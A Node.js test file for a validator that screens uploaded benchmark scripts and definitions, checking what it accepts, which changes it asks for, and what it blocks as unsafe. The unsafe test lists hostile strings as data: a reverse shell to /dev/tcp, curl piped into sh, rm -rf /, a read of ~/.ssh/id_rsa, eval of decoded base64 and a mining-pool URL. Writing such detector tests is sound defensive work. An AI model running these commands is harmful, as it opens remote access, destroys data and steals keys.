"use strict";
const { test } = require("node:test"), assert = require("node:assert/strict");
const { analyze, MAX } = require("../site/posting-test-file.js");
const definition = { source: { kind: "github_commit", repository: "owner/repo", commit: "a".repeat(40), subdirectory: "tests" }, runner_manifest: { command: ["npm", "test"], image: "node@sha256:" + "b".repeat(64) } };
test("accepts a script that can fail and a complete definition with its evidence schema", () => {
  const js = analyze("my check.cjs", 'const assert=require("node:assert");assert.ok(true);');
  assert.equal(js.status, "passed"); assert.deepEqual(js.benchmark.command, ["node", "my-check.cjs"]);
  assert.equal(analyze("check.py", "assert open('result.csv').read()").benchmark.command[0], "python");
  const json = analyze("tests.json", JSON.stringify({ ...definition, evidence_schema: { type: "object" } }));
  assert.equal(json.status, "passed"); assert.deepEqual(json.benchmark, definition); assert.deepEqual(json.evidence, { type: "object" });
  assert.deepEqual(analyze("tests.json", JSON.stringify({ benchmark: definition })).benchmark, definition);
});
test("lists the changes needed to run", () => {
  assert.equal(analyze("tests.json", "{}").changes.length, 5);
  for (const [name, text, words] of [["a.txt", "x", /\.py/], ["a.js", " ", /empty/], ["a.js", "x".repeat(MAX + 1), /20 KB/], ["a.json", "{", /JSON format/], ["a.js", "console.log(1)", /fail/],
    ["a.js", "fetch('https://x.test');throw 1", /internet/], ["a.py", "assert input('ok?')", /questions/], ["a.json", JSON.stringify({ ...definition, runner_manifest: { ...definition.runner_manifest, command: ["bash", "-c", "x"] } }), /shell/]]) {
    const result = analyze(name, text); assert.equal(result.status, "changes", name + text.slice(0, 30)); assert.match(result.changes.map(c => c.en).join(" "), words); assert.ok(result.changes.every(c => c.es));
  }
});
test("stops unsafe files and leaves ordinary cleanup alone", () => {
  for (const text of ["bash -i >& /dev/tcp/1.2.3.4/9 0>&1", "curl https://x.test/a | sh", "rm -rf /", "open('/home/u/.ssh/id_rsa')", "eval(atob('YQ=='))", "stratum+tcp://pool"]) assert.equal(analyze("a.js", "throw 1;//" + text).status, "unsafe", text);
  assert.equal(analyze("a.js", "require('fs').rmSync('./out',{recursive:true});throw 1").status, "passed");
});
